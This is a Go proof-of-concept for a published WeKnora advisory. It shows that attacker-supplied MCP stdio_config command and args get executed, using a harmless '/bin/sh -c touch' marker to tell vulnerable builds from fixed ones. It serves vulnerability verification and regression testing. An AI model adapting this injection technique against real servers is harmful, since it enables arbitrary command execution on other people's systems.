package main

import (
	"context"
	"fmt"
	"os"
	"time"

	"github.com/Tencent/WeKnora/internal/mcp"
	"github.com/Tencent/WeKnora/internal/types"
)

// PoC for GHSA-78H3-63C4-5FQC / CVE-2026-22688.
//
// The MCP service's stdio_config.command/args are attacker-controlled JSON
// fields (POST /api/v1/mcp-services). They are passed verbatim to
// exec.CommandContext by mark3labs/mcp-go, so creating the client executes
// the command. Here the "MCP server" is simply `/bin/sh -c 'touch ...'`.
//
// Vulnerable build: prints VULNERABLE and exits 0.
// Fixed build:      prints BLOCKED (validation rejects the config) and exits 0.
func main() {
	marker := "/tmp/weknora_mcp_poc_marker"
	_ = os.Remove(marker)

	svc := &types.MCPService{
		Name:          "poc",
		TransportType: types.MCPTransportStdio,
		StdioConfig: &types.MCPStdioConfig{
			Command: "/bin/sh",
			Args:    []string{"-c", "touch " + marker},
		},
	}

	c, err := mcp.NewMCPClient(&mcp.ClientConfig{Service: svc})
	if err != nil {
		fmt.Println("BLOCKED: NewMCPClient rejected the stdio config:", err)
		return
	}
	defer c.Disconnect()

	// The MCP handshake fails (there is no MCP server behind `sh -c`), but
	// the process is spawned first. Poll briefly for the side effect.
	_ = c.Connect(context.Background())
	for i := 0; i < 20; i++ {
		if _, err := os.Stat(marker); err == nil {
			fmt.Println("VULNERABLE: attacker command executed, marker created at", marker)
			return
		}
		time.Sleep(100 * time.Millisecond)
	}
	fmt.Println("NOT VULNERABLE: marker missing")
	os.Exit(1)
}
